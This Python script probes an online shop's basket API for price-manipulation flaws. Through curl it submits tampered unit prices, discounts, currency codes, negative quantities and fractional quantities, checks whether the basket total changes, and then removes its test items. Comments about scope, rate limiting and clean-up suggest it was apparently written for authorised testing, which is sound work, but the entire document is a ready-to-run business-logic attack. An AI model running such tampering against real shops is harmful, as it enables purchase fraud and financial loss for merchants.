import json, re, subprocess, sys, time
B, JAR = "https://shop.example.com", "/tmp/bl-RUN.jar"
WORD = "total"                                # the word beside the number on that page
def send(method, path, body=None):            # never follows a redirect: it can lead out of the scope
    time.sleep(1)
    cmd = ["curl", "-s", "-m", "20", "-b", JAR, "-c", JAR, "-w", "\n%{http_code}", "-X", method, B + path]
    if body: cmd += ["-H", "Content-Type: application/json", "-d", json.dumps(body)]
    text, code = subprocess.run(cmd, capture_output=True, text=True).stdout.rsplit("\n", 1)
    return code, " ".join(re.sub(r"<[^>]*>", " ", text).split())
honest = {"product": "tea-01", "count": 1, "unit_price": 20.00}
second = {"product": "tea-02", "unit_price": 5.00}                    # a cheaper product
SHAPES = (({"unit_price": 0.10}, {"unit_price": 0.20}), ({"discount": 19.00}, {"discount": 18.00}),
          ({"currency": "JPY"}, {"currency": "KRW"}), ({**second, "count": -1}, {**second, "count": -2}),
          ({"count": 0.5}, {"count": 0.25}))
def line(change={}):
    return send("POST", "/basket/lines", {**honest, **change})[0]
def last():                                   # the last number before the order
    code, text = send("GET", "/basket/summary")
    at = text.lower().rfind(WORD.lower())
    print("   ", code, text[max(at - 60, 0):at + 120])
    return at >= 0 and text[at:at + 40]
print("honest", line()); base = last()
if not base: sys.exit("no number: correct the path or WORD, or sign in")
try:
    for one, two in SHAPES:
        print(one, line(one))
        if last() == base: continue           # it did not move: next shape
        print(two, line(two)); last()
        break
finally:
    print("put back", line(), send("DELETE", "/basket/lines/tea-02")[0]); last()
